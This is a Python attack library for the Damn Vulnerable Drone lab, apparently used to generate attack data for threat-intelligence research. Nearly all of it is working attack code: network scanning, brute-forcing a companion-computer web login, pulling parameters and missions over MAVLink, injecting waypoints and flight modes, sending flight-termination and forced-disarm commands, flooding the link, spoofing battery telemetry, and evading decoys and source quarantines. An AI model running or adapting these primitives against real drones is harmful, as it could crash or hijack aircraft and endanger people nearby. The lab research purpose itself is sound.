#!/usr/bin/env python3
"""
DVD attack primitives for CTI data collection (runs INSIDE the attacker container, 10.13.0.240).

Each attack reproduces the action of the corresponding Damn Vulnerable Drone wiki page, but talks
directly to the companion computer's mavlink-routerd (tcp:10.13.0.3:5760, reachable from the attacker
on the simulator network) instead of a local MAVProxy (the wiki scripts assume 127.0.0.1:14550).
The attacker uses MAVLink system id 255 because DVD's FC trusts SYSID_MYGCS = 255 and MAVLink 2
signing is off.

usage: attack_lib.py <attack> [--duration S] [--rate HZ]
prints one JSON line per action: {"t": unix_time, "attack": ..., "event": ..., ...}
"""
import argparse
import json
import subprocess
import sys
import time

import os

ROUTER = os.environ.get("ATT_ROUTER", "tcp:10.13.0.3:5760")     # the attacker's CURRENT belief of the endpoint
CC_WEB = os.environ.get("ATT_WEB", "http://10.13.0.3:3000/login")   # endpoint learned in recon (or default)
COPTER_MODES = {"LAND": 9, "RTL": 6, "LOITER": 5, "GUIDED": 4, "AUTO": 3}


def emit(attack, event, **kw):
    print(json.dumps({"t": time.time(), "attack": attack, "event": event, **kw}), flush=True)


def mav(attack):
    """Connect and lock onto the autopilot's heartbeat (sysid 1, a real autopilot type).
    The router also forwards GCS/MAVProxy heartbeats, so the first heartbeat is not necessarily the FC."""
    from pymavlink import mavutil
    try:
        m = mavutil.mavlink_connection(ROUTER, source_system=255, source_component=190, retries=2)
    except Exception as e:
        emit(attack, "connected", ok=False, error=repr(e)[:120])
        raise
    hb, t_end = None, time.time() + 15
    while time.time() < t_end:
        x = m.recv_match(type="HEARTBEAT", blocking=True, timeout=1)
        if x is not None and x.get_srcSystem() == 1 and x.autopilot != mavutil.mavlink.MAV_AUTOPILOT_INVALID:
            hb = x
            break
    if hb is not None:
        m.target_system, m.target_component = 1, hb.get_srcComponent()
    emit(attack, "connected", ok=hb is not None, target=m.target_system,
         armed=bool(hb.base_mode & 128) if hb else None, custom_mode=hb.custom_mode if hb else None,
         mav_type=hb.type if hb else None)
    if hb is None:
        raise RuntimeError("no autopilot heartbeat")
    return m, mavutil


# ----------------------------------------------------------------------------- reconnaissance
def recon_scan(a, dur, rate):
    """Drone/CC/GCS discovery (wiki: Drone Discovery, Companion Computer Discovery): host + port scan."""
    """ATT_SCAN=full additionally sweeps all TCP ports of the CC (an attacker whose endpoint went stale)."""
    emit(a, "start")
    # ATT_RECON_NET / ATT_RECON_HOSTS: the segment the attacker sits on (default: the wired testbed network; the
    # Wi-Fi attacker scans 192.168.13.0/24 through its wlan interface)
    net = os.environ.get("ATT_RECON_NET", "10.13.0.0/24")
    hosts = os.environ.get("ATT_RECON_HOSTS", "10.13.0.2-5")
    cmds = [["nmap", "-n", "-sS", "-T4", "--top-ports", "251", "-oG", "-", net],
            ["nmap", "-n", "-sS", "-sV", "--version-light", "-T4", "-p", "22,554,3000,5760,5762,5763,8000",
             "-oG", "-", hosts]]
    auto = os.environ.get("ATT_SCAN_HOST") == "auto"
    if os.environ.get("ATT_SCAN") == "full":
        # ATT_SCAN_HOST (2026-12-17): the CC address on the attacker's segment (Wi-Fi attacker: 192.168.13.1)
        # ATT_SCAN_PORTS / ATT_SCAN_TIMING (2026-12-23, EVAL_CRITERIA §16): range and nmap timing of this sweep;
        # the defaults are the sweep every earlier run used
        # ATT_SCAN_HOST=auto (2026-12-25, EVAL_CRITERIA §25d): every host of the sweep that looks like the CC (an
        # open CC service port, ATT_CC_SIGNATURE) is swept in full, plus ATT_SCAN_CC (the published CC address):
        # an attacker who lost the CC follows it to a moved address
        timing = os.environ.get("ATT_SCAN_TIMING", "-T5 --min-rate 5000").split()
        cmds.append(["nmap", "-n", "-sS", *timing, "-p", os.environ.get("ATT_SCAN_PORTS", "1-65535"), "-oG", "-",
                     *([] if auto else [os.environ.get("ATT_SCAN_HOST", "10.13.0.3")])])
    open_ports = {}
    full_hosts = []
    for i, cmd in enumerate(cmds):
        if i == 2 and auto:
            sig = {int(p) for p in os.environ.get("ATT_CC_SIGNATURE", "22,554,3000").split(",")}
            full_hosts = sorted({h for h, ps in open_ports.items() if ps & sig} |
                                {os.environ.get("ATT_SCAN_CC", "10.13.0.3")})
            cmd = cmd + full_hosts
        if i == 1:
            # the service-port scan also covers every host the sweep found (a moved address such as an ip_shuffle
            # alias): the top-251 sweep does not include 5760, so without this a moved MAVLink endpoint was never
            # re-discovered, whatever the timing
            # never the attacker's own addresses: version detection against itself ran into the nmap timeout and
            # doubled the recon time (recon_versions, 2026-12-17)
            try:
                own = set(subprocess.run(["hostname", "-I"], capture_output=True, text=True, timeout=5).stdout.split())
            except Exception:  # noqa: BLE001
                own = set()
            extra = sorted(h for h in open_ports if h not in cmd and h not in own)
            cmd = cmd + extra
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=max(60, 2 * dur))
            out = r.stdout
        except subprocess.TimeoutExpired as e:
            out = (e.stdout or b"").decode() if isinstance(e.stdout, bytes) else (e.stdout or "")
            emit(a, "nmap_timeout", cmd=" ".join(cmd[:5]))
        for line in out.splitlines():
            if "Ports:" in line:
                host = line.split()[1]
                ports = [int(p.split("/")[0]) for p in line.split("Ports:")[1].split(",") if "/open/" in p]
                open_ports.setdefault(host, set()).update(ports)
    extra = {}
    if os.environ.get("ATT_FINGERPRINT") == "1":
        # protocol fingerprinting (EVAL_CRITERIA §16): read what each open port of the scanned CC sends unasked and
        # call it MAVLink iff a frame with a valid checksum decodes (start byte 0xFE v1 / 0xFD v2 + CRC, pymavlink)
        tf = time.time()
        if auto:
            # every fully swept CC-like host; ports the CC signature already explains are not read
            sig = {int(p) for p in os.environ.get("ATT_CC_SIGNATURE", "22,554,3000").split(",")}
            fps = {h: {p: _mav_fingerprint(h, p) for p in sorted(open_ports.get(h, set()) - sig)} for h in full_hosts}
            # a port that sent nothing unasked and is not MAVLink: does it speak HTTP (a moved web UI)?
            http = {h: [p for p, v in fp.items() if not v["mavlink"] and _http_fingerprint(h, p)]
                    for h, fp in fps.items()}
            extra = {"fingerprint": {h: {str(p): v for p, v in fp.items()} for h, fp in fps.items()},
                     "mavlink_ports": {h: [p for p, v in fp.items() if v["mavlink"]] for h, fp in fps.items()},
                     "http_ports": http, "full_hosts": full_hosts, "t_fingerprint_s": round(time.time() - tf, 3)}
        else:
            host = os.environ.get("ATT_SCAN_HOST", "10.13.0.3")
            fp = {p: _mav_fingerprint(host, p) for p in sorted(open_ports.get(host, set()))}
            extra = {"fingerprint": {str(p): v for p, v in fp.items()},
                     "mavlink_ports": {host: [p for p, v in fp.items() if v["mavlink"]]},
                     "t_fingerprint_s": round(time.time() - tf, 3)}
    emit(a, "end", open_ports={h: sorted(p) for h, p in open_ports.items()}, **extra)


def _http_fingerprint(host, port, timeout=2.0):
    """True iff the port answers an HTTP request with an HTTP status line"""
    import socket
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        s.sendall(b"GET / HTTP/1.0\r\nHost: x\r\n\r\n")
        got = s.recv(64)
        s.close()
        return got.startswith(b"HTTP/")
    except Exception:  # noqa: BLE001
        return False


def _mav_fingerprint(host, port, timeout=2.5):
    """{mavlink, n_bytes, first_byte}: connect, read for `timeout` s without sending, try to decode MAVLink"""
    import socket
    from pymavlink.dialects.v20 import ardupilotmega as mav2
    got, t_end = b"", time.time() + timeout
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(0.3)
        while time.time() < t_end and len(got) < 4096:
            try:
                b = s.recv(1024)
                if not b:
                    break
                got += b
            except socket.timeout:
                continue
        s.close()
    except OSError as e:
        return {"mavlink": False, "n_bytes": 0, "first_byte": None, "error": repr(e)[:60]}
    p = mav2.MAVLink(None)
    p.robust_parsing = True
    ok = False
    try:
        ok = any(m is not None and m.get_type() != "BAD_DATA" for m in (p.parse_buffer(got) or []))
    except Exception:  # noqa: BLE001
        ok = False
    return {"mavlink": bool(ok), "n_bytes": len(got), "first_byte": got[:1].hex() or None}


def mavlink_fingerprint(a, dur, rate):
    """Protocol fingerprinting: connect to the router and read the MAVLink stream (passive after connect)."""
    m, mu = mav(a)
    emit(a, "start")
    t_end, types = time.time() + dur, {}
    while time.time() < t_end:
        msg = m.recv_match(blocking=True, timeout=1)
        if msg:
            types[msg.get_type()] = types.get(msg.get_type(), 0) + 1
    emit(a, "end", msg_types=len(types))


# ----------------------------------------------------------------------------- credential access
def cc_bruteforce(a, dur, rate):
    """Companion Computer Web UI login brute force (wiki), password list from rockyou-style top list."""
    """ATT_WORDLIST=dvd adds drone-themed guesses (incl. the DVD default); generic lists do not contain it,
    so success / failure is a real outcome of the attacker's resources, not a script flag."""
    words = ["123456", "password", "admin", "12345678", "qwerty", "drone", "letmein", "dvd", "root",
             "toor", "changeme", "admin123", "pass", "1234", "uav", "companion", "pi", "raspberry"]
    if os.environ.get("ATT_WORDLIST") == "dvd":
        words = words[:9] + ["ardupilot", "mavlink", "cyberdrone", "skydrone"] + words[9:]
    emit(a, "start")
    t_end, n, found, answered = time.time() + dur, 0, None, 0
    while time.time() < t_end and found is None:
        for w in words:
            r = subprocess.run(["curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code} %{redirect_url}",
                                "-d", f"username=admin&password={w}", CC_WEB], capture_output=True, text=True)
            n += 1
            code, _, loc = r.stdout.partition(" ")
            answered += code != "000"
            if code in ("301", "302", "303") and "login" not in loc:
                found = w
                break
            time.sleep(1.0 / rate)
            if time.time() >= t_end:
                break
    emit(a, "end", attempts=n, answered=answered, success=found is not None,
         **({} if answered else {"error": "connection refused"}))


# ----------------------------------------------------------------------------- exfiltration
def param_extract(a, dur, rate):
    m, mu = mav(a)
    emit(a, "start")
    m.mav.param_request_list_send(m.target_system, m.target_component)
    t_end, n, names = time.time() + dur, 0, set()
    while time.time() < t_end:
        x = m.recv_match(type="PARAM_VALUE", blocking=True, timeout=1)
        if x:
            n += 1
            names.add(x.param_id)
    emit(a, "end", params=n, has_batt=any(k.startswith("BATT") for k in names),
         has_fs=any(k.startswith("FS_") for k in names), has_term=any("TERM" in k for k in names))


def mission_extract(a, dur, rate):
    m, mu = mav(a)
    emit(a, "start")
    got = 0
    t_end = time.time() + dur
    while time.time() < t_end:
        m.mav.mission_request_list_send(m.target_system, m.target_component)
        cnt = m.recv_match(type="MISSION_COUNT", blocking=True, timeout=3)
        if cnt:
            for i in range(min(cnt.count, 80)):
                m.mav.mission_request_int_send(m.target_system, m.target_component, i)
                if m.recv_match(type=["MISSION_ITEM_INT", "MISSION_ITEM"], blocking=True, timeout=1):
                    got += 1
            m.mav.mission_ack_send(m.target_system, m.target_component, 0)
        time.sleep(max(1.0, 5.0 / rate))
    emit(a, "end", items=got)


# ----------------------------------------------------------------------------- injection
def waypoint_inject(a, dur, rate):
    """Waypoint Injection (wiki): overwrite the mission with attacker waypoints."""
    m, mu = mav(a)
    emit(a, "start")
    wps = [(37.2420, -115.7975, 20), (37.2430, -115.7990, 20), (37.2440, -115.8000, 20)]
    m.mav.mission_count_send(m.target_system, m.target_component, len(wps))
    t_end, sent = time.time() + dur, 0
    while time.time() < t_end and sent < len(wps):
        req = m.recv_match(type=["MISSION_REQUEST", "MISSION_REQUEST_INT"], blocking=True, timeout=2)
        if req is None:
            continue
        lat, lon, alt = wps[req.seq]
        m.mav.mission_item_int_send(m.target_system, m.target_component, req.seq,
                                    mu.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT, mu.mavlink.MAV_CMD_NAV_WAYPOINT,
                                    0, 1, 0, 0, 0, 0, int(lat * 1e7), int(lon * 1e7), alt)
        sent += 1
    ack = m.recv_match(type="MISSION_ACK", blocking=True, timeout=3)
    emit(a, "end", items_sent=sent, ack=getattr(ack, "type", None))


def mode_inject(a, dur, rate):
    """Flight Mode Injection (wiki): force LAND / RTL repeatedly."""
    m, mu = mav(a)
    emit(a, "start")
    modes = ["LAND", "RTL", "LOITER"]
    t_end, i = time.time() + dur, 0
    while time.time() < t_end:
        mode = modes[i % len(modes)]
        m.mav.set_mode_send(m.target_system, mu.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, COPTER_MODES[mode])
        emit(a, "set_mode", mode=mode)
        i += 1
        time.sleep(max(2.0, 1.0 / rate))
    emit(a, "end", injections=i)


def flight_termination(a, dur, rate):
    """Flight Termination (wiki): MAV_CMD_DO_FLIGHTTERMINATION, then forced disarm."""
    m, mu = mav(a)
    emit(a, "start")
    m.mav.command_long_send(m.target_system, m.target_component, mu.mavlink.MAV_CMD_DO_FLIGHTTERMINATION,
                            0, 1, 0, 0, 0, 0, 0, 0)
    ack1 = m.recv_match(type="COMMAND_ACK", blocking=True, timeout=3)
    m.mav.command_long_send(m.target_system, m.target_component, mu.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
                            0, 0, 21196, 0, 0, 0, 0, 0)
    ack2 = m.recv_match(type="COMMAND_ACK", blocking=True, timeout=3)
    emit(a, "end", ack_term=getattr(ack1, "result", None), ack_disarm=getattr(ack2, "result", None))
    time.sleep(max(0, dur - 6))


def link_flood(a, dur, rate):
    """Communication Link Flooding (wiki): high-rate MAVLink traffic at the router."""
    m, mu = mav(a)
    emit(a, "start")
    t_end, n = time.time() + dur, 0
    while time.time() < t_end:
        m.mav.heartbeat_send(mu.mavlink.MAV_TYPE_GCS, mu.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0)
        m.mav.param_request_read_send(m.target_system, m.target_component, b"SYSID_MYGCS", -1)
        n += 2
        time.sleep(1.0 / rate)
    emit(a, "end", msgs=n)


def battery_spoof(a, dur, rate):
    """Battery Spoofing (wiki): forged SYS_STATUS / BATTERY_STATUS claiming sysid 1 (shown on the GCS)."""
    from pymavlink import mavutil as mu
    m = mu.mavlink_connection(ROUTER, source_system=1, source_component=1)
    emit(a, "start")
    t_end, n = time.time() + dur, 0
    while time.time() < t_end:
        m.mav.sys_status_send(0, 0, 0, 500, 9500, 1000, 3, 0, 0, 0, 0, 0, 0)
        m.mav.battery_status_send(0, mu.mavlink.MAV_BATTERY_FUNCTION_ALL, mu.mavlink.MAV_BATTERY_TYPE_LIPO,
                                  32767, [9500] + [65535] * 9, 1000, -1, -1, 3)
        n += 2
        time.sleep(1.0 / rate)
    emit(a, "end", msgs=n)


# ----------------------------------------------------------------------------- counter-moves (A2 attacker)
REAL_PARAM_MIN = 300          # ArduCopter publishes > 800 parameters; the rule is fixed before any measurement


def _mav_probe(endpoint, timeout):
    """connect to a candidate MAVLink endpoint, request the parameter list and return what came back
    {heartbeat, param_count, types, t_s}; never raises"""
    from pymavlink import mavutil
    t0, out = time.time(), {"endpoint": endpoint, "heartbeat": False, "param_count": None, "types": []}
    try:
        m = mavutil.mavlink_connection(endpoint, source_system=255, source_component=190, retries=0)
    except Exception as e:  # noqa: BLE001
        out.update(error=repr(e)[:80], t_s=round(time.time() - t0, 3))
        return out
    types, asked = set(), False
    t_end = time.time() + timeout
    while time.time() < t_end:
        x = m.recv_match(blocking=True, timeout=0.5)
        if x is None:
            continue
        ty = x.get_type()
        types.add(ty)
        if ty == "HEARTBEAT" and x.get_srcSystem() == 1 and not asked:
            out["heartbeat"] = True
            m.target_system, m.target_component = 1, x.get_srcComponent()
            m.mav.param_request_list_send(1, x.get_srcComponent())
            asked = True
        # the router passes on answers to other clients too, so a parameter can arrive before the first heartbeat
        if ty == "PARAM_VALUE" and x.get_srcSystem() == 1:
            out["param_count"] = int(x.param_count)
        if out["heartbeat"] and out["param_count"] is not None:
            break
    try:
        m.close()
    except Exception:  # noqa: BLE001
        pass
    out.update(types=sorted(types), t_s=round(time.time() - t0, 3))
    return out


def decoy_check(a, dur, rate):
    """After fingerprinting: is the MAVLink endpoint a decoy?  Rule (fixed in advance): the endpoint answers a
    PARAM_REQUEST_LIST with param_count < REAL_PARAM_MIN, or sends no ATTITUDE within the observation, -> decoy.
    With ATT_BYPASS=1 and verdict decoy, the attacker sweeps every TCP port of the CC and tries each open port
    (other than the web UI) as a MAVLink endpoint; bypass = an endpoint with param_count >= REAL_PARAM_MIN."""
    emit(a, "start")
    t0 = time.time()
    host, port = ROUTER.split(":")[1], ROUTER.split(":")[2]
    p = _mav_probe(ROUTER, min(dur, 15))
    verdict = None
    if p["param_count"] is not None:
        verdict = "decoy" if p["param_count"] < REAL_PARAM_MIN else "real"
    elif p["heartbeat"]:
        verdict = "decoy" if "ATTITUDE" not in p["types"] else "real"
    t_decide = round(time.time() - t0, 3)
    res = {"verdict": verdict, "param_count": p["param_count"], "msg_types": len(p["types"]),
           "has_attitude": "ATTITUDE" in p["types"], "t_decide_s": t_decide, "connected": p["heartbeat"]}
    if verdict == "decoy" and os.environ.get("ATT_BYPASS") == "1":
        tb = time.time()
        r = subprocess.run(["nmap", "-n", "-sS", "-T5", "--min-rate", "5000", "-p", "1-65535", "-oG", "-", host],
                           capture_output=True, text=True, timeout=120)
        ports = []
        for line in r.stdout.splitlines():
            if "Ports:" in line:
                ports += [int(q.split("/")[0]) for q in line.split("Ports:")[1].split(",") if "/open/" in q]
        tried, bypass = [], None
        for q in ports:
            if q in (int(port), 3000):
                continue
            pr = _mav_probe(f"tcp:{host}:{q}", 6)
            tried.append({"port": q, "heartbeat": pr["heartbeat"], "param_count": pr["param_count"]})
            if pr["param_count"] is not None and pr["param_count"] >= REAL_PARAM_MIN:
                bypass = q
                break
        res.update(open_ports=ports, tried=tried, bypass_port=bypass, bypass=bypass is not None,
                   t_bypass_s=round(time.time() - tb, 3))
    emit(a, "end", **res)


def probe_endpoints(endpoints, timeout):
    """decoy_check's rule on several endpoints at the same time: {"host:port": {mavlink, param_count, verdict}}"""
    from concurrent.futures import ThreadPoolExecutor

    def one(ep):
        p = _mav_probe("tcp:" + ep, timeout)
        if not p["heartbeat"]:
            verdict = None
        elif p["param_count"] is not None:
            verdict = "decoy" if p["param_count"] < REAL_PARAM_MIN else "real"
        else:
            verdict = "real" if "ATTITUDE" in p["types"] else "decoy"
        return ep, {"mavlink": p["heartbeat"], "param_count": p["param_count"], "verdict": verdict, "t_s": p["t_s"]}

    with ThreadPoolExecutor(max_workers=16) as pool:
        return dict(pool.map(one, endpoints))


def _nmap_open(args, timeout):
    r = subprocess.run(["nmap", "-n", "-sS", "-T5", "--min-rate", "5000", *args, "-oG", "-"], capture_output=True,
                       text=True, timeout=timeout)
    out = {}
    for line in r.stdout.splitlines():
        if "Ports:" in line:
            out[line.split()[1]] = [int(p.split("/")[0]) for p in line.split("Ports:")[1].split(",") if "/open/" in p]
    return {h: ps for h, ps in out.items() if ps}


def target_rescan(a, dur, rate):
    """Partial re-discovery of a target the attacker already knows (profile A4), cheaper than a new recon_scan.
      ATT_RESCAN=ports    every TCP port of the known hosts (ATT_RESCAN_HOSTS): the port has moved
      ATT_RESCAN=address  the known ports (ATT_RESCAN_PORTS) on the whole segment (ATT_RESCAN_NET): the address has
      ATT_RESCAN=probe    no scan, only look at the endpoints in ATT_RESCAN_ENDPOINTS
    Every open port outside ATT_CC_SIGNATURE is then checked at the same time: MAVLink or not, decoy or not, HTTP."""
    emit(a, "start")
    env, t0 = os.environ, time.time()
    mode = env["ATT_RESCAN"]
    if mode == "ports":
        found = _nmap_open(["-p", "1-65535", *env["ATT_RESCAN_HOSTS"].split(",")], 180)
    elif mode == "address":
        found = _nmap_open(["-p", env["ATT_RESCAN_PORTS"], env["ATT_RESCAN_NET"]], 180)
    else:
        found = {}
        for ep in env["ATT_RESCAN_ENDPOINTS"].split(","):
            h, _, p = ep.rpartition(":")
            found.setdefault(h, []).append(int(p))
    t_scan = time.time() - t0
    signature = {int(p) for p in env.get("ATT_CC_SIGNATURE", "22,554,3000").split(",")}
    eps = [f"{h}:{p}" for h, ps in found.items() for p in ps if p not in signature]
    probes = probe_endpoints(eps, float(env.get("ATT_PROBE_S", "6")))
    # a scan has seen port 3000 open; a probe of a known endpoint has not
    http = {h: [p for p in ps if (p == 3000 and mode != "probe") or (
        (p == 3000 or (f"{h}:{p}" in probes and not probes[f"{h}:{p}"]["mavlink"])) and _http_fingerprint(h, p))]
        for h, ps in found.items()}
    emit(a, "end", mode=mode, open_ports=found, probes=probes, http_ports=http, t_scan_s=round(t_scan, 2),
         t_probe_s=round(time.time() - t0 - t_scan, 2))


def quarantine_probe(a, dur, rate):
    """Evasion of a source quarantine by a changed source address: the measurement script has given the attacker
    a fresh address (ATT_SRC); open the MAVLink TCP endpoint from it and wait for the autopilot heartbeat."""
    import socket
    from pymavlink.dialects.v20 import ardupilotmega as mavd
    src = os.environ.get("ATT_SRC", "")
    host, port = ROUTER.split(":")[1], int(ROUTER.split(":")[2])
    emit(a, "start", src=src)
    t0, ok_conn, hb = time.time(), False, False
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    try:
        if src:
            s.bind((src, 0))
        s.connect((host, port))
        ok_conn = True
        parser = mavd.MAVLink(None)
        parser.robust_parsing = True
        t_end = time.time() + min(dur, 8)
        while time.time() < t_end and not hb:
            try:
                data = s.recv(4096)
            except socket.timeout:
                continue
            if not data:
                break
            for m in parser.parse_buffer(data) or []:
                if m.get_type() == "HEARTBEAT" and m.get_srcSystem() == 1:
                    hb = True
    except OSError as e:
        emit(a, "socket", error=repr(e)[:80])
    finally:
        s.close()
    emit(a, "end", src=src, tcp_connected=ok_conn, heartbeat=hb, t_s=round(time.time() - t0, 3))


ATTACKS = {
    "decoy_check": (decoy_check, 1.0), "quarantine_probe": (quarantine_probe, 1.0),
    "target_rescan": (target_rescan, 1.0),
    "recon_scan": (recon_scan, 1.0), "mavlink_fingerprint": (mavlink_fingerprint, 1.0),
    "cc_bruteforce": (cc_bruteforce, 4.0), "param_extract": (param_extract, 1.0),
    "mission_extract": (mission_extract, 1.0), "waypoint_inject": (waypoint_inject, 1.0),
    "mode_inject": (mode_inject, 0.5), "flight_termination": (flight_termination, 1.0),
    "link_flood": (link_flood, 200.0), "battery_spoof": (battery_spoof, 5.0),
}

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("attack", choices=sorted(ATTACKS))
    p.add_argument("--duration", type=float, default=40)
    p.add_argument("--rate", type=float, default=None)
    x = p.parse_args()
    fn, default_rate = ATTACKS[x.attack]
    try:
        fn(x.attack, x.duration, x.rate or default_rate)
    except Exception as e:  # keep the collector running; the failure is recorded in the run log
        emit(x.attack, "error", error=repr(e))
        sys.exit(1)
